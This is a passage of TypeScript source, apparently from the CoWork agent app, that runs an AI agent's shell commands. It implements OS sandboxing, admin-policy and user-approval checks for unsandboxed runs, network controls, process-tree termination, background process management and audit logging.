      policies.runtime.allowUnsandboxedShell === true &&
      process.env[UNSANDBOXED_SHELL_OVERRIDE_ENV] === "1"
    );
  }

  private shouldAllowShellNetwork(policies: AdminPolicies, invocationApproved = false): boolean {
    return canEnableSubprocessNetwork(this.workspace.permissions, policies, invocationApproved);
  }

  /** Whether policy lets the user approve one command to run without an OS sandbox. */
  private canAskToRunUnsandboxed(policies: AdminPolicies): boolean {
    return (
      !policies.runtime.requireSandboxForShell && policies.runtime.allowUnsandboxedShell === true
    );
  }

  /** Whether a command must go through `acquireCommandSandbox` before it may run. */
  private needsCommandSandbox(
    command: string,
    policies: AdminPolicies,
    networkApproved: boolean,
  ): boolean {
    return (
      this.workspace.permissions.sandboxType === "space" ||
      shouldSandboxShellCommand({
        persistentShellAllowed: shouldUsePersistentShell(command),
        requireSandboxForShell: policies.runtime.requireSandboxForShell,
        accessSandboxMode: this.workspace.permissions.accessSandboxMode,
        accessApprovalPolicy: this.workspace.permissions.accessApprovalPolicy,
        hasScopedAccessRules:
          hasEffectiveFilesystemScope(this.workspace.path, this.workspace.permissions) ||
          (this.workspace.permissions.accessDomainRules?.length || 0) > 0,
      }) ||
      !this.shouldAllowShellNetwork(policies, networkApproved)
    );
  }

  /**
   * Whether `acquireCommandSandbox` would ask to run this command without a sandbox. Known
   * before the command's own approval, one card can say both things and be answered once.
   */
  private async willAskToRunUnsandboxed(
    command: string,
    policies: AdminPolicies,
  ): Promise<boolean> {
    if (
      !this.canAskToRunUnsandboxed(policies) ||
      this.allowUnsandboxedShellFallback(policies) ||
      !this.shouldAllowShellNetwork(policies, true) ||
      !this.needsCommandSandbox(command, policies, true)
    )
      return false;
    try {
      const sandbox = await createSandbox(
        this.workspace,
        this.workspace.permissions.sandboxType || "auto",
      );
      await sandbox.cleanup();
      return sandbox.type === "none";
    } catch {
      // The command meets the same error when it gets its sandbox, and reports it there.
      return false;
    }
  }

  /**
   * The OS sandbox a shell command must run in. Returns null when policy lets
   * the command run without one (the caller then spawns it directly) and throws
   * when it may not run at all. The caller owns and must clean up the sandbox.
   */
  private async acquireCommandSandbox(
    command: string,
    options: {
      cwd: string;
      timeout?: number;
      policies: AdminPolicies;
      signal?: AbortSignal;
      background?: boolean;
      networkApproved: boolean;
      unsandboxedApproved?: boolean;
    },
  ): Promise<ISandbox | null> {
    const sandbox = await createSandbox(
      this.workspace,
      this.workspace.permissions.sandboxType || "auto",
    );
    let acquired = false;
    try {
      const policies = options.policies;
      const sandboxAllowed = policies.runtime.allowedSandboxTypes.includes(sandbox.type);
      if (sandbox.type === "none" || !sandboxAllowed) {
        if (!this.shouldAllowShellNetwork(policies, options.networkApproved)) {
          this.daemon.logEvent(this.taskId, "sandbox_denied", {
            tool: "run_command",
            reason: "no_os_sandbox_available",
            sandboxType: sandbox.type,
          });
          throw new Error(
            "run_command requires an OS-level sandbox to enforce network restrictions.",
          );
        }
        if (this.allowUnsandboxedShellFallback(policies)) {
          this.daemon.logEvent(this.taskId, "shell_sandbox_bypassed", {
            command,
            cwd: options.cwd,
            reason:
              sandbox.type === "none" ? "no_os_sandbox_available" : "sandbox_type_not_allowed",
            sandboxType: sandbox.type,
            requireSandboxForShell: policies.runtime.requireSandboxForShell,
            overrideEnv: UNSANDBOXED_SHELL_OVERRIDE_ENV,
          });
          return null;
        }
        // Windows, and Linux without Docker, have no OS sandbox CoWork can use. When the
        // admin policy permits unsandboxed shell (and does not require a sandbox), let the
        // user explicitly approve this one command running unsandboxed instead of failing
        // every command. The prompt cannot be auto-approved, bundled or answered by a
        // "never ask" profile (that denies, failing closed).
        const unsandboxedApprovalAllowed =
          sandbox.type === "none" && this.canAskToRunUnsandboxed(policies);
        if (unsandboxedApprovalAllowed) {
          const approvedUnsandboxed =
            options.unsandboxedApproved === true ||
            (await this.daemon.requestApproval(
              this.taskId,
              "run_command",
              UNSANDBOXED_APPROVAL_TEXT,
              {
                command,
                cwd: options.cwd,
                ...(options.background ? { background: true } : { timeout: options.timeout }),
                approvalPreview: { label: "Command", text: command },
                unsandboxed: true,
                reason: "no_os_sandbox_available",
              },
              { allowAutoApprove: false, requireExplicitApproval: true, signal: options.signal },
            ));
          if (approvedUnsandboxed) {
            this.daemon.logEvent(this.taskId, "shell_sandbox_bypassed", {
              command,
              cwd: options.cwd,
              reason: "user_approved_no_os_sandbox",
              sandboxType: sandbox.type,
              platform: process.platform,
            });
            return null;
          }
        }
        this.daemon.logEvent(this.taskId, "sandbox_denied", {
          tool: "run_command",
          command,
          cwd: options.cwd,
          reason: sandbox.type === "none" ? "no_os_sandbox_available" : "sandbox_type_not_allowed",
          sandboxType: sandbox.type,
          allowedSandboxTypes: policies.runtime.allowedSandboxTypes,
        });
        throw new Error(
          sandbox.type === "none"
            ? policies.runtime.requireSandboxForShell
              ? `run_command requires an OS-level sandbox by admin policy, and none is available on this computer. Install Docker (or use macOS), or ask your admin to change requireSandboxForShell.`
              : unsandboxedApprovalAllowed
                ? `run_command was not approved to run without an OS sandbox. Approve the command when asked, install Docker to run commands sandboxed, or use write_file / edit_file for file changes.`
                : `run_command requires an OS-level sandbox, and none is available on this computer. Install Docker (or use macOS), use write_file / edit_file for file changes, or ask your admin to set allowUnsandboxedShell=true.`
            : `run_command sandbox type "${sandbox.type}" is blocked by admin policy.`,
        );
      }
      acquired = true;
      return sandbox;
    } finally {
      if (!acquired) await sandbox.cleanup();
    }
  }

  private warnUnforwardedSandboxEnv(env: Record<string, string> | undefined): void {
    if (env && Object.keys(env).length > 0) {
      this.daemon.logEvent(this.taskId, "tool_warning", {
        tool: "run_command",
        message:
          "Custom command environment variables are not forwarded to sandboxed shell execution.",
        envKeys: Object.keys(env),
      });
    }
  }

  /** Whether a sandboxed shell command may use the network; logs the decision. */
  private resolveSandboxShellNetwork(
    policies: AdminPolicies,
    sandboxType: string,
    networkApproved: boolean,
  ): boolean {
    // SPACE's initial backend is deliberately offline, even when this profile
    // permits local subprocess networking. There is no implicit cloud egress.
    if (sandboxType === "space") return false;
    const allowShellNetwork = this.shouldAllowShellNetwork(policies, networkApproved);
    if (this.workspace.permissions?.network === true) {
      this.daemon.logEvent(this.taskId, "network_policy_decision", {
        action: allowShellNetwork ? "allow" : "deny",
        url: "shell://run_command",
        domain: "",
        toolName: "run_command",
        reason: allowShellNetwork
          ? "admin_shell_network_enabled"
          : "shell_network_requires_admin_coarse_allow",
        ruleSource: "admin_policy",
        sandboxType,
      });
    }
    return allowShellNetwork;
  }

  private async runCommandInSandbox(
    command: string,
    options: {
      cwd: string;
      timeout: number;
      promptPrefix: string;
      env?: Record<string, string>;
      policies: AdminPolicies;
      signal?: AbortSignal;
      beforeEffect: () => Promise<void>;
      networkApproved: boolean;
      unsandboxedApproved: boolean;
    },
  ): Promise<{
    success: boolean;
    stdout: string;
    stderr: string;
    exitCode: number | null;
    truncated?: boolean;
    terminationReason?: CommandTerminationReason;
  } | null> {
    const policies = options.policies;
    const sandbox = await this.acquireCommandSandbox(command, options);
    if (!sandbox) return null;
    try {
      await options.beforeEffect();
      this.warnUnforwardedSandboxEnv(options.env);

      this.daemon.logEvent(this.taskId, "command_output", {
        command,
        cwd: options.cwd,
        type: "start",
        output: `${options.promptPrefix}${command}\n`,
        sandboxType: sandbox.type,
      });

      const allowShellNetwork = this.resolveSandboxShellNetwork(
        policies,
        sandbox.type,
        options.networkApproved,
      );

      this.processSessionId++;
      this.clearEscalationTimeouts();
      this.userKillRequested = false;
      const sandboxCwd =
        sandbox.type === "docker"
          ? resolveDockerSandboxCwd(this.workspace.path, options.cwd)
          : options.cwd;
      // The kernel denies TCP listeners when network access is off. The
      // process-group monitor is supplementary and never grants authority.
      const guardLoopback = sandbox.type === "macos" && !allowShellNetwork;
      const loopbackGuard: { violation?: LoopbackListenerViolation; unwatch?: () => void } = {};
      if (sandbox.type === "space") this.activeRemoteController = new AbortController();
      const result = await sandbox.execute(command, [], {
        signal: this.activeRemoteController
          ? AbortSignal.any([
              this.activeRemoteController.signal,
              ...(options.signal ? [options.signal] : []),
            ])
          : options.signal,
        cwd: sandboxCwd,
        timeout: options.timeout,
        maxOutputSize: MAX_OUTPUT_SIZE,
        allowNetwork: allowShellNetwork,
        allowLoopbackListen: false,
        onProcess: (process) => {
          this.activeProcess = process;
          this.activeProcessGroupPid = null;
          if (guardLoopback && isValidPid(process.pid)) {
            loopbackGuard.unwatch = getLoopbackListenerGuard().watch(process.pid, (violation) => {
              loopbackGuard.violation = violation;
              this.killProcess(true, "system");
            });
          }
        },
      });
      loopbackGuard.unwatch?.();
      const listenerViolationMessage = loopbackGuard.violation
        ? describeLoopbackViolation(loopbackGuard.violation)
        : undefined;

      const stdout = this.sanitizeCommandOutput(result.stdout);
      let stderr = this.sanitizeCommandOutput(result.stderr);
      if (listenerViolationMessage) {
        stderr = stderr ? `${stderr}\n${listenerViolationMessage}` : listenerViolationMessage;
      }
      if (result.exitCode !== 0 && !stdout.trim() && !stderr.trim() && !result.error) {
        stderr = buildEmptyCommandFailureMessage({
          exitCode: result.exitCode,
          cwd: options.cwd,
          workspacePath: this.workspace.path,
          sandboxType: sandbox.type,
        });
      }
      if (stdout) {
        this.daemon.logEvent(this.taskId, "command_output", {
          command,
          cwd: options.cwd,
          type: "stdout",
          output: stdout,
          sandboxType: sandbox.type,
        });
      }
      if (stderr) {
        this.daemon.logEvent(this.taskId, "command_output", {
          command,
          cwd: options.cwd,
          type: "stderr",
          output: stderr,
          sandboxType: sandbox.type,
        });
      }

      const sandboxRuntimeFailure = isSandboxRuntimeFailure(stderr, result.exitCode);
      const terminationReason: CommandTerminationReason = this.userKillRequested
        ? "user_stopped"
        : listenerViolationMessage
          ? "error"
          : result.timedOut
            ? "timeout"
            : result.error || sandboxRuntimeFailure
              ? "error"
              : "normal";
      const success = terminationReason === "normal" && result.exitCode === 0;
      // The SPACE sandbox has a shorter limit of its own and no background runs.
      const timedOutAfterMs =
        terminationReason === "timeout" && sandbox.type !== "space" ? options.timeout : undefined;
      const errorMessage =
        listenerViolationMessage ||
        result.error ||
        (sandboxRuntimeFailure
          ? `Shell sandbox failed before command completion: sandbox-exec aborted${result.exitCode !== null ? ` (exit ${result.exitCode})` : ""}. If this command was creating or editing files, use write_file or edit_file instead of shell heredocs/redirection.`
          : undefined) ||
        (terminationReason === "timeout"
          ? timedOutAfterMs === undefined
            ? "Command timed out"
            : `Command timed out after ${timedOutAfterMs / 1000}s`
          : terminationReason === "user_stopped"
            ? "Command stopped by user"
            : !success
              ? `Command exited with code ${result.exitCode}`
              : undefined);

      this.daemon.logEvent(this.taskId, "command_output", {
        command,
        cwd: options.cwd,
        type: "end",
        exitCode: result.exitCode,
        success,
        terminationReason,
        sandboxType: sandbox.type,
      });

      this.daemon.logEvent(this.taskId, "tool_result", {
        tool: "run_command",
        success,
        exitCode: result.exitCode,
        terminationReason,
        error: errorMessage,
        sandboxType: sandbox.type,
      });

      return {
        success,
        stdout,
        stderr,
        exitCode: result.exitCode,
        truncated:
          result.truncated ??
          (result.stdout.includes(OUTPUT_TRUNCATED_MARKER) ||
            result.stderr.includes(OUTPUT_TRUNCATED_MARKER)),
        terminationReason,
        ...(timedOutAfterMs === undefined ? {} : { timedOutAfterMs }),
      };
    } finally {
      this.activeRemoteController = null;
      this.activeProcess = null;
      this.activeProcessGroupPid = null;
      this.clearEscalationTimeouts();
      this.userKillRequested = false;
      await sandbox.cleanup();
    }
  }

  /**
   * Clear all pending escalation timeouts
   * Called when process exits to prevent killing reused PIDs
   */
  private clearEscalationTimeouts(): void {
    for (const timeout of this.escalationTimeouts) {
      clearTimeout(timeout);
    }
    this.escalationTimeouts = [];
    this.killInProgress = false;
  }

  /**
   * Send input to the currently running command's stdin
   */
  sendStdin(input: string): boolean {
    if (!this.activeProcess || !this.activeProcess.stdin || this.activeProcess.killed) {
      return false;
    }
    try {
      const store = connectorPauseStore();
      store.authorize(
        {
          workspaceId: this.workspace.id,
          taskId: this.taskId,
          serverId: "@agent/shell",
          tool: "run_command",
        },
        store.revision(),
        () => this.activeProcess!.stdin!.write(input),
      );
      // Echo the input to show it was sent
      this.daemon.logEvent(this.taskId, "command_output", {
        type: "stdin",
        output: input,
      });
      return true;
    } catch (error) {
      log.error("Failed to write to stdin:", error);
      return false;
    }
  }

  /**
   * Check if a command is currently running
   */
  hasActiveProcess(): boolean {
    return (
      this.activeRemoteController !== null ||
      (this.activeProcess !== null && !this.activeProcess.killed)
    );
  }

  /**
   * Kill the currently running command and all its child processes
   * @param force - If true, send SIGKILL immediately. Otherwise, try SIGINT first, then SIGTERM, then SIGKILL.
   * @param initiator - "system" stops a command that timed out or whose tool call was aborted;
   *   the caller reports why, and the command is not reported as stopped by the user.
   */
  killProcess(force: boolean = false, initiator: "user" | "system" = "user"): boolean {
    if (this.activeRemoteController) {
      if (initiator === "user") this.userKillRequested = true;
      this.activeRemoteController.abort();
      return true;
    }
    if (!this.activeProcess || this.activeProcess.killed) {
      return false;
    }

    const pid = this.activeProcess.pid;
    if (!isValidPid(pid)) {
      log.error(`Invalid PID for kill: ${pid}`);
      return false;
    }
    const ownsProcessGroup = this.activeProcessGroupPid === pid;

    // Prevent multiple concurrent kill chains (security: avoid race conditions)
    if (this.killInProgress && !force) {
      log.info(`Kill already in progress, ignoring duplicate request`);
      return true; // Return true since a kill is already underway
    }

    // Capture session ID to verify we're killing the right process in escalation timeouts
    const currentSessionId = this.processSessionId;

    // Mark this as a user-initiated kill so the close handler can signal the agent
    const byUser = initiator === "user";
    if (byUser) this.userKillRequested = true;

    if (force) {
      // Force kill - immediate SIGKILL to entire process tree
      // Clear any pending escalation timeouts first
      this.clearEscalationTimeouts();

      try {
        signalProcessTree(pid, "SIGKILL", ownsProcessGroup);
        releaseHeldOutput(this.activeProcess);
        if (byUser) {
          this.daemon.logEvent(this.taskId, "command_output", {
            type: "error",
            output: "\n[Process tree force killed by user]\n",
          });
        }
        return true;
      } catch (error) {
        log.error("Failed to force kill process tree:", error);
        return false;
      }
    }

    // Mark kill as in progress to prevent duplicate escalation chains
    this.killInProgress = true;

    try {
      // Send SIGINT (Ctrl+C) to gracefully interrupt the process tree
      killProcessTree(pid, "SIGINT");
      if (byUser) {
        this.daemon.logEvent(this.taskId, "command_output", {
          type: "error",
          output: "\n^C [Process tree interrupted by user]\n",
        });
      }

      // Set up escalation: if still running after 2s, send SIGTERM to tree
      // If still running after 4s, send SIGKILL to tree
      // These timeouts are tracked so they can be cancelled if process exits
      const childProcess = this.activeProcess;

      const sigtermTimeout = setTimeout(() => {
        // Verify this is still the same process session (prevents PID reuse attacks)
        if (currentSessionId !== this.processSessionId) {
          log.info(`Session ID mismatch, skipping SIGTERM escalation`);
          return;
        }
        if (childProcess && !childProcess.killed && childProcess.pid === pid) {
          // Additional safety: verify we own this process before killing
          if (!isProcessOwnedByCurrentUser(pid)) {
            log.warn(`Process ${pid} no longer owned by current user, skipping SIGTERM`);
            return;
          }
          try {
            killProcessTree(pid, "SIGTERM");
            this.daemon.logEvent(this.taskId, "command_output", {
              type: "error",
              output: "[Escalating to SIGTERM for process tree...]\n",
            });
          } catch {
            /* Process may have exited */
          }
        }
      }, 2000);
      this.escalationTimeouts.push(sigtermTimeout);

      const sigkillTimeout = setTimeout(() => {
        // Verify this is still the same process session (prevents PID reuse attacks)
        if (currentSessionId !== this.processSessionId) {
          log.info(`Session ID mismatch, skipping SIGKILL escalation`);
          return;
        }
        if (childProcess && !childProcess.killed && childProcess.pid === pid) {
          // Additional safety: verify we own this process before killing
          // The group remains ours if the shell exited but children still hold
          // its pipes open. Session identity above prevents a stale escalation.
          if (!ownsProcessGroup && !isProcessOwnedByCurrentUser(pid)) {
            log.warn(`Process ${pid} no longer owned by current user, skipping SIGKILL`);
            return;
          }
          try {
            signalProcessTree(pid, "SIGKILL", ownsProcessGroup);
            this.daemon.logEvent(this.taskId, "command_output", {
              type: "error",
              output: "[Escalating to SIGKILL for process tree...]\n",
            });
          } catch {
            /* Process may have exited */
          }
        }
      }, 4000);
      this.escalationTimeouts.push(sigkillTimeout);
      // Wait past the last escalation: closing the output earlier would cancel it.
      releaseHeldOutput(this.activeProcess, 5000);

      return true;
    } catch (error) {
      log.error("Failed to kill process tree:", error);
      this.killInProgress = false;

      // Try SIGTERM as fallback
      try {
        killProcessTree(pid, "SIGTERM");
        return true;
      } catch {
        // Last resort: SIGKILL
        try {
          signalProcessTree(pid, "SIGKILL", ownsProcessGroup);
          return true;
        } catch {
          return false;
        }
      }
    }
  }

  async cancelPersistentShellSession(): Promise<void> {
    const shellSessions = ShellSessionManager.getInstance();
    const session = shellSessions.getSessionInfo(this.taskId, this.workspace.id);
    if (session) await shellSessions.stopSessionById(session.id);
  }

  /**
   * Start a command that keeps running (dev server, watcher) and return after a
   * short startup window with whatever it printed. It goes through the same
   * approval, policy, sandbox and environment path as runCommand.
   */
  async startBackgroundCommand(
    command: string,
    options?: {
      cwd?: string;
      env?: Record<string, string>;
      signal?: AbortSignal;
      startupWaitMs?: unknown;
      onAttemptExit?: (exitCode: number | null, stopped: boolean) => void;
      authorizeDispatch?: () => Promise<void>;
      /** Name of the terminal tab that shows the process to the user. */
      title?: unknown;
    },
  ): Promise<Record<string, unknown>> {
    const manager = getBackgroundProcessManager();
    // Refuse before asking anyone to approve a command that could not start.
    manager.assertCanStart(this.taskId);
    const { cwd, policies, beforeEffect, networkApproved, unsandboxedApproved } =
      await this.authorizeCommand(command, options, true);
    // Authorize the original spelling (including deny rules) before normalizing it.
    if (process.platform !== "win32") command = trailingBackgroundCommand(command) ?? command;
    manager.assertCanStart(this.taskId);
    if (options?.signal?.aborted) {
      throw new Error("Command execution cancelled after approval expired");
    }

    const started: { processId?: string } = {};
    const onListenerViolation = (violation: LoopbackListenerViolation) => {
      if (!started.processId) return;
      const message = describeLoopbackViolation(violation);
      manager.appendNotice(this.taskId, started.processId, `\n[${message}]\n`);
      this.daemon.logEvent(this.taskId, "log", { message, processId: started.processId });
      void manager
        .stop(this.taskId, started.processId, "listened_on_non_loopback_address")
        .catch(() => undefined);
    };
    let launch: BackgroundProcessLaunch | null = null;
    if (this.needsCommandSandbox(command, policies, networkApproved)) {
      const sandbox = await this.acquireCommandSandbox(command, {
        cwd,
        policies,
        signal: options?.signal,
        background: true,
        networkApproved,
        unsandboxedApproved,
      });
      if (sandbox) {
        try {
          await beforeEffect();
        } catch (error) {
          sandbox.cleanup();
          throw error;
        }
        launch = this.launchSandboxedBackground(sandbox, command, cwd, {
          env: options?.env,
          policies,
          onListenerViolation,
          networkApproved,
        });
      }
    }
    if (!launch) {
      await beforeEffect();
      launch = this.launchDirectBackground(command, cwd, options?.env);
    }

    const summary = manager.start({
      taskId: this.taskId,
      command,
      title: options?.title,
      cwd,
      launch,
      normalizeChunk: (chunk) => this.sanitizeCommandOutput(stripScriptControlCodes(chunk)),
      redact: (text) => this.sanitizeCommandOutput(text),
      onExit: (exited) => {
        options?.onAttemptExit?.(exited.exit_code, exited.status === "stopped");
        this.daemon.logEvent(this.taskId, "log", {
          message:
            exited.status === "stopped"
              ? `Background process ${exited.process_id} stopped`
              : `Background process ${exited.process_id} exited with code ${exited.exit_code ?? "unknown"}`,
          processId: exited.process_id,
          exitCode: exited.exit_code,
        });
      },
    });
    launch.onLetGo = retainBackgroundAction(launch.child);
    const processId = summary.process_id;
    started.processId = processId;
    this.daemon.logEvent(this.taskId, "log", {
      message: `Started background process ${processId}: ${command}`,
      processId,
      pid: summary.pid,
      cwd,
      sandboxType: summary.sandbox,
    });

    await manager.waitForStartup(this.taskId, processId, options?.startupWaitMs, options?.signal);
    const startup = manager.read(this.taskId, processId);
    const status = manager.summary(this.taskId, processId);
    const failed = !status.running && status.exit_code !== 0;
    return {
      success: !failed,
      background: true,
      ...status,
      startup_output: startup.output,
      next_offset: startup.next_offset,
      ...(startup.truncated ? { truncated: true } : {}),
      ...(failed
        ? {
            error:
              status.status === "stopped"
                ? `Background command was stopped during startup (${status.stop_reason}).`
                : `Background command exited during startup with code ${status.exit_code ?? "unknown"}.`,
            exitCode: status.exit_code,
            stdout: startup.output,
          }
        : {}),
      terminal_tab: {
        id: processId,
        title: status.title,
        link: terminalTabMarkdownLink(status.title, processId),
      },
      next_steps: status.running
        ? (manager.keepsAfterExit() && status.sandbox === "none"
            ? "It keeps running, also after this run ends. "
            : "It keeps running. ") +
          "The user can watch it in the task's terminal panel, in a tab named " +
          `"${status.title}"; when you mention it, link that tab as ` +
          `${terminalTabMarkdownLink(status.title, processId)} so they can open it with a click. ` +
          "Read new output with process_output, and stop it with stop_process when you no longer need it."
        : "The command already finished, so it did not need background: true.",
    };
  }

  private launchSandboxedBackground(
    sandbox: ISandbox,
    command: string,
    cwd: string,
    options: {
      env?: Record<string, string>;
      policies: AdminPolicies;
      networkApproved: boolean;
      onListenerViolation: (violation: LoopbackListenerViolation) => void;
    },
  ): BackgroundProcessLaunch {
    if (typeof sandbox.spawnProcess !== "function") {
      sandbox.cleanup();
      throw new Error(
        `The ${sandbox.type} sandbox cannot keep a command running in the background.`,
      );
    }
    this.warnUnforwardedSandboxEnv(options.env);
    const allowShellNetwork = this.resolveSandboxShellNetwork(
      options.policies,
      sandbox.type,
      options.networkApproved,
    );
    const docker = sandbox.type === "docker";
    const guardLoopback = sandbox.type === "macos" && !allowShellNetwork;
    let spawned: ReturnType<NonNullable<ISandbox["spawnProcess"]>>;
    try {
      spawned = sandbox.spawnProcess("/bin/sh", ["-c", command], {
        cwd: docker ? resolveDockerSandboxCwd(this.workspace.path, cwd) : cwd,
        allowNetwork: allowShellNetwork,
        allowLoopbackListen: false,
        detached: !docker,
      });
    } catch (error) {
      sandbox.cleanup();
      throw error;
    }
    const child = spawned.process;
    const unwatch =
      guardLoopback && isValidPid(child.pid)
        ? getLoopbackListenerGuard().watch(child.pid, options.onListenerViolation)
        : () => undefined;
    const notes: string[] = [];
    if (docker) {
      notes.push(
        "Runs inside a Docker container with no published ports: only commands in that container can connect to it. The host, browser tools and canvas cannot reach it.",
      );
    }
    if (guardLoopback) {
      notes.push(
        "Shell network access is off: TCP listeners are denied. Dev servers require network access enabled by the task profile and administrator policy.",
      );
    }
    return {
      child,
      sandboxType: sandbox.type,
      reachableFromHost: !docker,
      notes,
      signalTree: (signal) => {
        signalProcessTree(child.pid, signal, !docker);
        // Killing the docker client does not stop its container.
        if (docker) spawned.cleanup();
      },
      release: () => {
        unwatch();
        spawned.cleanup();
        sandbox.cleanup();
      },
    };
  }

  private launchDirectBackground(
    command: string,
    cwd: string,
    env: Record<string, string> | undefined,
  ): BackgroundProcessLaunch {
    const { resolvedShell, safeEnv, effectiveCommand } = this.prepareDirectSpawn(command, env);
    const group = process.platform !== "win32";
    const relay =
      group && getBackgroundProcessManager().keepsAfterExit() ? startOutputRelay() : null;
    let child: ChildProcess;
    try {
      child = dispatchExternal(() =>
        spawn(resolvedShell, getShellArgs(resolvedShell, effectiveCommand), {
          cwd,
          env: safeEnv,
          // Lead a process group so stopping it reaches everything it started.
          detached: group,
          stdio: relay ? ["ignore", relay.input, relay.input] : ["pipe", "pipe", "pipe"],
          windowsHide: true,
        }),
      );
    } finally {
      // The command holds its own copy; the relay ends when the last holder does.
      relay?.input.destroy();
    }
    return {
      child,
      ...(relay ? { output: relay.output, canOutliveHost: true } : {}),
      sandboxType: "none",
      reachableFromHost: true,
      signalTree: (signal) => signalProcessTree(child.pid, signal, group),
    };
  }

  /** process_output: new output and status of a background process, or the task's list. */
  async getBackgroundProcessOutput(
    input: {
      process_id?: unknown;
      since_offset?: unknown;
      tail_lines?: unknown;
      max_chars?: unknown;
      wait_ms?: unknown;
    } = {},
    signal?: AbortSignal,
  ): Promise<Record<string, unknown>> {
    const manager = getBackgroundProcessManager();
    const processId = typeof input.process_id === "string" ? input.process_id.trim() : "";
    if (!processId) {
      return { success: true, processes: manager.list(this.taskId) };
    }
    await manager.waitForOutput(this.taskId, processId, input.since_offset, input.wait_ms, signal);
    const output = manager.read(this.taskId, processId, {
      sinceOffset: input.since_offset,
      tailLines: input.tail_lines,
      maxChars: input.max_chars,
    });
    const notify =
      !signal?.aborted &&
      this.daemon.canReceiveBackgroundProcessCompletion?.(this.taskId) &&
      manager.observeQuietPoll(this.taskId, processId, output, (summary, finalOutput) =>
        this.daemon.notifyBackgroundProcessCompletion(this.taskId, summary, finalOutput),
      );
    return {
      success: true,
      ...manager.summary(this.taskId, processId),
      ...output,
      ...(notify
        ? {
            notify_on_complete: true,
            // A child agent or automation run ends with its turn, and a later notice would be lost.
            note:
              this.daemon.canReceiveCompletionAfterTurn?.(this.taskId) === false
                ? "This process is quiet. Its exit code and final output will reach this session automatically while you are still working. Do other work meanwhile. This task ends when your turn ends, so if nothing else remains, wait for it with process_output wait_ms instead of ending the turn."
                : "This process is quiet. Its exit code and final output will reach this session automatically. Do not poll or sleep to wait for it again. Do other work, or end this turn with a brief status.",
          }
        : {}),
    };
  }

  /** stop_process: stop a background process of this task and its whole tree. */
  async stopBackgroundProcess(
    input: { process_id?: unknown } = {},
  ): Promise<Record<string, unknown>> {
    const manager = getBackgroundProcessManager();
    const processId = typeof input.process_id === "string" ? input.process_id.trim() : "";
    if (!processId) {
      throw new Error(
        "stop_process needs process_id. Call process_output without arguments to list this task's background processes.",
      );
    }
    const before = manager.summary(this.taskId, processId);
    const after = await manager.stop(this.taskId, processId);
    const finalOutput = manager.read(this.taskId, processId, { tailLines: 40 });
    if (before.running) {
      this.daemon.logEvent(this.taskId, "log", {
        message: `Stopped background process ${processId}`,
        processId,
      });
    }
    return {
      success: true,
      ...after,
      ...(before.running ? {} : { already_exited: true }),
      final_output: finalOutput.output,
    };
  }

  /** Stop every background process of this task (task cancelled). */
  async stopAllBackgroundProcesses(reason: string): Promise<number> {
    return getBackgroundProcessManager().stopAllForTask(this.taskId, reason);
  }

  /**
   * Execute a shell command (requires command tools from the active access profile and user
   * approval unless auto-approve is enabled).
   */
  async runCommand(
    command: string,
    options?: {
      cwd?: string;
      timeout?: number;
      env?: Record<string, string>;
      signal?: AbortSignal;
      authorizeDispatch?: () => Promise<void>;
      verifyShellContext?: () => Promise<void>;
    },
  ): Promise<RunCommandResult> {
    const { cwd, policies, beforeEffect, networkApproved, unsandboxedApproved } =
      await this.authorizeCommand(command, options);
    const workbooks = await snapshotWorkbooks(command, cwd, [cwd, this.workspace.path]);
    const stopTracking = await this.trackCommandFiles(command, cwd);
    try {
      const result = await this.runAuthorizedCommand(
        command,
        cwd,
        policies,
        beforeEffect,
        networkApproved,
        unsandboxedApproved,
        options,
      );
      const hinted = withTimeoutHint(
        command,
        withShellAppleScriptHint(
          command,
          await this.restoreWorkbookFormulaResults(workbooks, result),
        ),
      );
      if (!hinted.success || hinted.hint) return hinted;
      const hint = await unrunTestsHint(command, cwd, this.workspace);
      return hint ? { ...hinted, hint } : hinted;
    } finally {
      await stopTracking?.().catch((error) => {
        log.warn("Could not record files changed by a command:", error);
      });
    }
  }

  /** Lets the task's file count include workspace files this command names and changes. */
  private async trackCommandFiles(
    command: string,
    cwd: string,
  ): Promise<(() => Promise<void>) | undefined> {
    try {
      const files: string[] = [];
      for (const candidate of extractArtifactPathCandidates(command).slice(0, MAX_TRACKED_FILES)) {
        const file = path.resolve(cwd, candidate);
        const relative = path.relative(this.workspace.path, file);
        if (relativePathEscapes(relative) || relative.split(path.sep)[0] === ".cowork") continue;
        // A link may lead out of the workspace.
        const real = await fsp.realpath(file).catch(() => file);
        const root = await fsp.realpath(this.workspace.path);
        if (real !== file && real !== path.join(root, relative)) continue;
        if (evaluateWorkspaceFilesystemAccess(this.workspace, real, "read").decision !== "allow") {
          continue;
        }
        files.push(file);
      }
      return files.length > 0
        ? await this.daemon.trackCommandFiles?.(this.taskId, files)
        : undefined;
    } catch (error) {
      log.warn("Could not track files named by a command:", error);
      return undefined;
    }
  }

  /**
   * Scripts that edit workbooks (openpyxl above all) keep formulas but drop their cached results
   * on save, so previews and data-only readers show "=D2*E2" instead of values. After a command
   * finishes, compute the missing results of the workbooks it created or changed and write them
   * into the file in place, leaving formulas and formatting as saved. Only files the workspace
   * may write are touched; the result says what was restored and what still has no result.
   */
  private async restoreWorkbookFormulaResults(
    snapshot: WorkbookSnapshot,
    result: RunCommandResult,
  ): Promise<RunCommandResult> {
    // A stopped command may have left a half-written file behind.
    if (result.terminationReason && result.terminationReason !== "normal") return result;
    if (this.workspace.permissions?.write === false) return result;
    let changed: string[];
    try {
      changed = await findChangedWorkbooks(snapshot);
    } catch (error) {
      log.warn("Could not check workbooks changed by a command:", error);
      return result;
    }
    const notes: string[] = [];
    for (const file of changed.slice(0, MAX_RESTORED_WORKBOOKS)) {
      try {
        const realPath = await fsp.realpath(file);
        if (
          evaluateWorkspaceFilesystemAccess(this.workspace, realPath, "write").decision !== "allow"
        ) {
          continue;
        }
        const restore = await restoreXlsxFormulaCaches(realPath);
        const relative = path.relative(this.workspace.path, file);
        const label = relative && !relativePathEscapes(relative) ? relative : file;
        const note = describeFormulaCacheRestore(label, restore);
        if (note) notes.push(note);
      } catch (error) {
        log.warn(`Could not restore formula results in ${file}:`, error);
      }
    }
    return notes.length > 0 ? { ...result, workbookNotes: notes } : result;
  }

  /**
   * Every check and approval run_command applies before it starts anything.
   * Background starts go through exactly the same path.
   */
  private async authorizeCommand(
    command: string,
    options?: {
      cwd?: string;
      timeout?: number;
      signal?: AbortSignal;
      authorizeDispatch?: () => Promise<void>;
    },
    background = false,
  ): Promise<{
    cwd: string;
    policies: AdminPolicies;
    beforeEffect: () => Promise<void>;
    networkApproved: boolean;
    unsandboxedApproved: boolean;
  }> {
    const approvedScope = this.getShellAccessScopeFingerprint(this.workspace);
    if (options?.signal?.aborted) {
      throw new Error("Command execution cancelled before approval");
    }
